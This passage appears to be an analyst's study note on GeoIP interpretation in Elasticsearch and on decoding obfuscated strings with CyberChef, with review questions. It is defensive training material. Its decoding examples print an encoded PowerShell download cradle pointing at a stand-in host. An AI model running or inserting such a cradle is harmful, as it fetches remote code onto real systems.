To work offline, put the `.mmdb` file in an `ingest-geoip` folder under each node's config directory, and name it in the processor with `database_file`. Let's try it with the practice database.

```bash
docker exec es mkdir -p /usr/share/elasticsearch/config/ingest-geoip
docker cp Practice-City.mmdb es:/usr/share/elasticsearch/config/ingest-geoip/Practice-City.mmdb

curl -s -XPUT localhost:9200/_ingest/pipeline/geo-practice -H 'Content-Type: application/json' -d '
{"processors":[{"geoip":{"field":"destination.ip","target_field":"destination.geo",
                         "database_file":"Practice-City.mmdb"}}]}'
```

- `docker exec … mkdir`, `docker cp`: create `ingest-geoip` under the config directory inside the container (`/usr/share/elasticsearch/config`) and put the file there. Outside a container, use `config/ingest-geoip` in the installation directory.
- `"database_file":"Practice-City.mmdb"`: use this file instead of the default database.

Trying three addresses:

**(Actual output)** (line breaks added for readability)

```text
{"destination":{"geo":{"country_name":"Exampleland","city_name":"Port Sample",
                       "location":{"lat":-33.0,"lon":151.0},"country_iso_code":"XA"},
                "ip":"203.0.113.80"}}
{"destination":{"geo":{"country_name":"Docuvia","country_iso_code":"XC"},"ip":"198.51.100.140"}}
{"destination":{"ip":"10.10.6.14"}}
```

Note two things. The private address got **neither location fields nor a tag**, because "not in the database" isn't an error. And the fields added by default **don't include the accuracy radius**. When I gave the processor `"properties":["country_iso_code","city_name","location","accuracy_radius"]`, `"accuracy_radius":100` was added too. If you're going to plot points on a map, keep this value, so nobody forgets that a single dot is really a circle with a 100 km radius.

### 5.6 Interpreting location data { #geoip-interpretation }

**(Hypothetical)** Looking up one of the threat intel team's IPs returns "Exampleland, Port Sample". Can the report say "the attacker is in Exampleland"?

- ① Observed fact: **this edition (build time) of this database** **estimates** that the address range is near Port Sample in Exampleland (within a 100 km radius).
- ② Hypothesis: the equipment using that address is in that area. Whether the attacker uses it directly, or it's a rented server or a VPN exit, we don't know yet.
- ③ Conclusion that needs more evidence: "the attacker is located in X" can't be said from a location database alone. Start with the ASN database to see **whose network it is** (a hosting provider, a mobile carrier, a home broadband provider), then look for other evidence such as other activity from the same address or information from outside agencies.

GeoIP is still very useful. It shines when you're looking for **deviations from a baseline**, such as "a lot of data suddenly went to a country we never normally connect to", and when you're **skimming** tens of thousands of addresses grouped by country or ASN. Use it **to decide where to look first**, not as the basis for a conclusion.

## 6. CyberChef: peeling encoding layers one at a time { #cyberchef }

### 6.1 What CyberChef is { #cyberchef-what }

**CyberChef** is a web-based tool released by GCHQ, a UK government agency. You drag hundreds of **operations** (encoding, compression, encryption, format conversion and more) into a sequence to build a **recipe**, then run your input through it. In lesson 2.14 we decoded PowerShell's `-EncodedCommand` with `base64` and `iconv`; CyberChef does the same in a few clicks, and its strength is that you can **see the result of every step** as you go.

Think of it as a **cooking recipe**: "soak → peel → blanch", where the order matters and changing it changes the result. Where the analogy breaks: a ruined dish goes in the bin, but in CyberChef you can toggle steps on and off and reorder them **as many times as you like**. That makes it good for trial and error when you don't know what the encoding is.

### 6.2 Three recipes you'll use often { #cyberchef-recipes }

Below is **how to build** each recipe. The results were checked with command-line tools that do the same job.

**① PowerShell encoded commands: `From Base64` → `Decode text` (UTF-16LE (1200))**

PowerShell's `-EncodedCommand` converts the command to **UTF-16LE** and then Base64-encodes it, so decoding the Base64 alone leaves null bytes between the characters. Strings like this tend to have an unusual number of `A`s (null bytes often show up as `A` in Base64).

```text
KABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAHUAcABkAGEAdABlAC0AYwBoAGUAYwBrAC4AZQB4AGEAbQBwAGwAZQAuAG8AcgBnAC8AcAAnACkA
```

```bash
base64 -d enc1.txt | iconv -f UTF-16LE -t UTF-8
```

**(Actual output)**

```text
(New-Object Net.WebClient).DownloadString('http://update-check.example.org/p')
```

Leave out `iconv` and decode only the Base64, and you see `\0` (null) between the characters: `(\0N\0e\0w\0…`. In CyberChef, if dots or gaps appear between the characters after just `From Base64`, add `Decode text` and choose the `UTF-16LE (1200)` encoding.

**② Compressed, then Base64: `From Base64` → `Gunzip`**

When a large chunk is hidden inside a script, it's often gzip-compressed and then Base64-encoded. These strings typically **start with `H4sI`**, because gzip's first bytes `1f 8b 08` become `H4sI` in Base64.

```text
H4sIAAAAAAAAAwXBqxKAIBQFwF+xIQHoVs0YDGYeZwBFYJjr4Oe7O2sMsdsLjiYNkifsmhMKcbnVUXI1/qCeSphZJGqLUm/zhiBchLslPvO0DFl7UI3xH3SGDwROAAAA
```

```bash
base64 -d enc2.txt | gunzip
```

**(Actual output)**

```text
(New-Object Net.WebClient).DownloadString('http://update-check.example.org/p')
```

**③ Before it goes in a report: `Defang URL`, `Defang IP Addresses`**

Paste a malicious address as is into a report or a chat and someone may click it by mistake, or a tool may turn it into a live link. So you **defang** it, changing `http` to `hxxp` and `.` to `[.]`, so it can't be clicked. CyberChef has dedicated operations for this. Something similar on the command line:

```bash
echo 'http://update-check.example.org/p' | sed -e 's/^http/hxxp/' -e 's/\./[.]/g'
```

**(Actual output)**

```text
hxxp://update-check[.]example[.]org/p
```

!!! tip "Treat Magic as a suggestion"
    CyberChef's `Magic` operation looks at the input and **guesses** which operations might fit. It's great for finding a lead on an unfamiliar string, but it's a guess: don't put its output straight into a report. Build the recipe yourself from the suggested operations and **check every step**.

### 6.3 When the input is sensitive { #cyberchef-privacy }

According to CyberChef's own documentation, **all processing happens in your browser**, and your input and recipe aren't sent to the CyberChef web server. Even so, keep two rules when handling case material.

- **Use a downloaded copy.** CyberChef can be downloaded in full and run without internet access. Keep a copy in your isolated analysis environment and the question "did you paste evidence into an external website?" never comes up.
- **Be careful sharing links.** A CyberChef URL can carry the recipe **and the input**, so copying the address to send a colleague your recipe can send the evidence along with it. If you only want to share the recipe, clear the input before copying, or save the recipe separately and send that.

## 7. How to use this in real investigations { #in-practice }

1. Start with **hashes of everything as received**. For compressed files, record the hash of the file as received separately from the hash of its decompressed content (section 2.3).
2. Handle logs with `zgrep` and `zcat -f`, and record the evidence period and any gaps with a **per-file table of first and last timestamps** (section 2.3).
3. Write loops as `for f in *.pcap` with `"$f"`, run many files through `find -print0 | xargs -0`, and **check totals against the original** (sections 3.1–3.2).
4. Do session-level work (extracting bodies, following streams) on **a merged pcap** (section 3.3).
5. For archives: **list → new empty folder → extract as an ordinary user → hash**. Filter the listing for `../` and absolute paths (section 4).
6. Record the **database version** and **accuracy radius** with every GeoIP result, and use location to set priorities, not to draw conclusions (section 5).
7. Decode with CyberChef (a downloaded copy) or the command line, and defang addresses that go into reports (section 6).
8. With every result, add **what was examined, and how much of it**. Especially when the answer is 0.

## 8. 2026 updates { #updates-2026 }

- **[Supplement] GeoLite needs an account and key, and old editions must be deleted** (checked: 2026-12-09). MaxMind's free databases are downloaded with an account and licence key, and the free licence requires deleting old editions within 30 days of a new release. MaxMind describes IP geolocation as **inherently imprecise**, with accuracy radii from a few kilometres to 1,000 km. [MaxMind: GeoLite](https://dev.maxmind.com/geoip/geolite2-free-geolocation-data), [MaxMind: Updating databases](https://dev.maxmind.com/geoip/updating-databases).
- **[Supplement] Elasticsearch's GeoIP databases update themselves, and expire if cut off for too long** (checked: 2026-12-09). By default it checks for a new edition every 3 days (`ingest.geoip.downloader.poll.interval`); if it can't connect for 30 days the databases expire and documents get the `_geoip_expired_database` tag. If the database was never downloaded in the first place, documents get a `_geoip_database_unavailable_…` tag, as I confirmed directly in section 5.5. There's also an `ip_location` processor that uses the same databases. [Elastic: GeoIP processor](https://www.elastic.co/docs/reference/enrich-processor/geoip-processor).
- **[Caution] The same log can get different locations depending on when it was ingested.** Because of the two points above, the location attached at ingest time and the location from a later look-up can differ. Note in your report that locations added in the ingest pipeline came from **the edition current at the time**.
- **[Supplement] A CyberChef URL can contain the input** (checked: 2026-12-09). The official documentation says processing happens only in the browser, and also explains that copying the URL lets you share the recipe and input together. [CyberChef README](https://github.com/gchq/CyberChef).
- **[Supplement] Wireshark has used MaxMind's `.mmdb` format since 2.6** (checked: 2026-12-09). Earlier versions used the old GeoIP format, so the setting name in older how-to articles (*GeoIP database directories*) differs from current versions. [Wireshark Wiki: HowToUseGeoIP](https://wiki.wireshark.org/HowToUseGeoIP).

## 9. Summary { #summary }

- Search compressed logs with `zgrep`, not `grep`; use `zcat -f` to read them back to back, and order the files by **time**, not by name. A per-file table of first and last timestamps shows the evidence period.
- A `$(ls …)` loop splits names on spaces. Use wildcards and quotes, or `find -print0 | xargs -0`, and check totals against the original.
- pcaps split by time cut sessions in half. Do session-level work such as extracting bodies after merging with `mergecap`.
- List archives with `7z l -slt` before extracting. ZIP listings are plaintext, `unzip` can't open AES ZIPs, and 7z header encryption hides even the names. Filter out `../` and absolute paths.
- GeoIP gives an estimated location. Record the database version and accuracy radius, and use it to set priorities rather than draw conclusions. Without a database, tshark returns 0 and Elasticsearch adds a tag.
- CyberChef peels encoding layers one at a time with recipes. Use a downloaded copy, and make sure shared URLs don't carry the input.

## Review questions { #review }

**Question 1. (Silent failure)** A junior analyst reports that `grep -c beacon /var/log/squid/access.log*` returned 0 for every file, so "there were no requests to that address in the last two weeks". What would you check first?

??? success "Answer and explanation"
    Check whether the file list includes `.gz` (or `.xz`, `.bz2`) files. `grep` reads compressed bytes as they are, so it can't find text inside compressed files and returns 0 without an error. Search again with `zgrep` (or the tool for that format). Also check that two weeks' worth of data is actually in the files. Depending on rotation settings, a shorter period may be all that's left, so check the first and last timestamps per file as in section 2.3 and record exactly which period was examined.

**Question 2. (Order)** When a bundle of logs was forwarded by email, every file's modification time was changed to the same time. How would you put them in order to read oldest first? What's the most reliable method?

??? success "Answer and explanation"
    `ls -tr` looks at modification times, so it's no use. `ls -rv` compares the rotation numbers numerically and lists the highest number (the oldest) first. The most reliable method is to check **the first and last timestamps inside each file** directly (the loop in section 2.3), because naming schemes vary between servers (settings such as `dateext` add dates to names), while the timestamps inside the content don't change when the file is copied. After reading them back to back, count the lines where time goes backwards and confirm it's 0.

**Question 3. (Spaces)** Find two problems with this loop and fix them.

```bash
for f in $(find . -name '*.pcap'); do tshark -r $f -q -z io,stat,0 2>/dev/null; done
```

??? success "Answer and explanation"
    ① The output of `$(find …)` is split on spaces and newlines, so a file name with spaces becomes several words. ② `$f` isn't quoted, so it's split again inside the loop. On top of that, `2>/dev/null` throws away the "file not found" errors, so the failure is invisible. A fixed version is, for example, `find . -name '*.pcap' -print0 | xargs -0 -n1 sh -c 'echo "== $1"; tshark -r "$1" -q -z io,stat,0' _`. It prints the file name with each output, and leaves out `2>/dev/null` at first so you can see errors.

**Question 4. (Sessions)** You need to follow one TCP stream with a particular host across 24 pcaps split by the hour. Merging all 24 would be too big. What would you do?

??? success "Answer and explanation"
    First find the time window the stream spans (from flow records or per-file counts). Pick the files in that window plus **the files either side of the boundaries**, filter each one down to that host (and port if needed) with BPF to make small files (`tcpdump -r input -w output 'host 10.10.6.14 and port 80'`), and merge them with `mergecap`. Then follow the stream or extract the body from the merged file. Following it in each file separately cuts the session, as in section 3.3, and you only get fragments.

**Question 5. (Archives)** Extracting `evidence.zip` from the endpoint team with `unzip -P infected` gives `need PK compat. v5.1 (can do v4.6)`. A colleague says "the password must be wrong". Are they right? What would you do?

??? success "Answer and explanation"
    No. The message means the archive was made with a scheme `unzip` doesn't support (usually AES encryption). Check `Method` with `7z l -slt evidence.zip` and you'll likely see something like `AES-256`; extract it with `7z x -pinfected -onewfolder evidence.zip`. Before extracting, check the listing for `../` or absolute paths, and record the hashes of the extracted files.

**Question 6. (Interpretation)** The listing of a ZIP carved from network traffic shows `customer_list_2026.xlsx`, 1,204,331 bytes, `Method = ZipCrypto Deflate`. You don't know the password. What can you write in the report, and what can't you?

??? success "Answer and explanation"
    **You can write:** that a ZIP of that size was transferred at that time; that according to its listing it contained an entry with that name and original size; and that it was encrypted with ZipCrypto (you can also record the CRC). **You can't write:** that the file's actual content was a customer list. Whoever builds an archive can name entries anything. To say anything about the content you need the original file on the endpoint (same name, same size, CRC comparison) or the password. You can also note that ZipCrypto is a weak scheme vulnerable to a known-plaintext attack, so there may be a way to recover the content if the legal process and approvals are in place.

**Question 7. (GeoIP)** On a Kibana dashboard map, a suspicious connection is plotted as a precise dot on one city. A manager says "we've found where the attacker is". How would you explain it?

??? success "Answer and explanation"
    That dot is **that edition of the database's estimate** of where the address range is. The accuracy radius could be tens or hundreds of kilometres (the default processor settings leave this value out, so keep `accuracy_radius` as well), and if it's a VPN, cloud or hosting provider address, it's the server's location, not the attacker's. The database is also updated continually, so the location attached at ingest time may differ from today's. Check whose network it is via the ASN, and look at it alongside other evidence before saying anything about location.

**Question 8. (No database)** In tshark, `ip.geoip.country == "Exampleland"` returned 0, and in Elasticsearch the documents for the same address have no `geo` field. Do both results mean "there was no traffic with that country"? What would you check in each case?

??? success "Answer and explanation"
    Not necessarily. If no MaxMind database folder is configured, tshark never creates the GeoIP fields at all, so it returns 0. Check Wireshark's *MaxMind database directories* setting or the `-o 'uat:maxmind_db_paths:"folder"'` option, and with a database hooked up, confirm that `ip.geoip.country` appears on any packet at all. In Elasticsearch, check whether the documents' `tags` contain `_geoip_database_unavailable_…` or `_geoip_expired_database`. If there's no tag and no `geo` field, the address simply isn't in the database (a private address, for instance).

**Question 9. (CyberChef)** A colleague decoded a suspicious PowerShell command in CyberChef, copied the page URL and emailed it to a contact at an external partner. What might be wrong with that?

??? success "Answer and explanation"
    A CyberChef URL can carry **the input** as well as the recipe, so the evidence string from the case (which might include internal host names, user names or internal addresses) may have gone outside the organisation as is. And if the URL points at the public CyberChef site, the recipient connects to that site the moment they open it (even though the processing happens in the browser). To share only the recipe, clear the input before copying the URL, or save the recipe separately and send that; for evidence, use a downloaded copy in an isolated environment.

## References { #references }

- Tools used in this environment: GNU gzip 1.12 (`zgrep`, `zcat`), GNU grep 3.11, GNU findutils 4.9.0 (`find`, `xargs`), GNU coreutils 9.4 (`ls`, `base64`, `sha256sum`), bash 5.2, GNU awk, glibc `iconv` 2.39, tshark, mergecap and capinfos 4.2.2, 7-Zip 23.01, Info-ZIP UnZip 6.00 and Zip 3.0, `mmdblookup` 1.9.1, Python `mmdb-writer`, Elasticsearch 9.4.3. Outputs obtained on 2026-12-09.
- GNU, [gzip manual](https://www.gnu.org/software/gzip/manual/gzip.html) (with `--force` and `--stdout` together, non-gzip input is copied through unchanged, i.e. `zcat -f`); `zgrep` is documented in the `zgrep(1)` man page in the gzip package; [findutils manual](https://www.gnu.org/software/findutils/manual/html_mono/find.html) (`-print0`, `xargs -0`, `-P`). Checked: 2026-12-09.
- logrotate, [logrotate(8) man page](https://man7.org/linux/man-pages/man8/logrotate.8.html) (`rotate`, `compress`, `delaycompress`, `dateext`). Checked: 2026-12-09.
- Wireshark, [mergecap man page](https://www.wireshark.org/docs/man-pages/mergecap.html), [User's Guide: MaxMind Database Paths](https://wireshark.org/docs/wsug_html_chunked/ChMaxMindDbPaths.html), [Wiki: HowToUseGeoIP](https://wiki.wireshark.org/HowToUseGeoIP). Checked: 2026-12-09.
- PKWARE, [ZIP file format specification (APPNOTE.TXT)](https://pkware.cachefly.net/webdocs/casestudies/APPNOTE.TXT) (traditional encryption, central directory). For 7-Zip, the help bundled with the installation and `7z --help` (`l -slt`, `-mhe`, `-mem`).
- E. Biham and P. Kocher, "A Known Plaintext Attack on the PKZIP Stream Cipher", Fast Software Encryption 1994. The classic study of ZipCrypto's weakness.
- Snyk, [Zip Slip vulnerability research](https://security.snyk.io/research/zip-slip-vulnerability) (2018). Checked: 2026-12-09.
- MaxMind, [GeoLite free data](https://dev.maxmind.com/geoip/geolite2-free-geolocation-data), [Updating databases (geoipupdate)](https://dev.maxmind.com/geoip/updating-databases), [GeoIP.conf reference](https://github.com/maxmind/geoipupdate/blob/main/doc/GeoIP.conf.md). Checked: 2026-12-09.
- Elastic, [GeoIP processor](https://www.elastic.co/docs/reference/enrich-processor/geoip-processor) (automatic downloads, `database_file`, `properties`, expiry tag). Checked: 2026-12-09.
- GCHQ, [CyberChef](https://github.com/gchq/CyberChef) (README: in-browser processing, running a downloaded copy, recipe and input in the URL). Operation names were checked against the repository's operation list (v11.7.0, checked: 2026-12-09).

!!! note "About this page"
    A personal study note, rewritten in my own words from several learning resources. The logs, pcap slices, archives, practice GeoIP database and encoding examples are all my own, and the scenario and names are hypothetical.
